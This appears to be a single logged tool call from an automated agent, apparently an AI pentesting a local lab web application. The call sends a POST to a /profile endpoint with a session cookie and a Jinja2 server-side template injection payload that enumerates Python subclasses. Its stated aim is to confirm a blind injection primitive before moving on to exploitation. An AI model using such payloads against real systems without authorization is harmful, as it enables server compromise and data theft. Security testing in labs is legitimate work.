# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回500则条件表达式true分支触发异常，确认500/302布尔盲注原语可行","directly_call_identifier":"test_jinja2_conditional_500_primitive","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","https":"auto","method":"POST","post-params":"name={{''.__class__.__mro__[1].__subclasses__()}}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"identifier":"test_jinja2_conditional_500_primitive","next_movements":[{"id":"ssti_blind_exploit_via_500","op":"doing"}]}
```

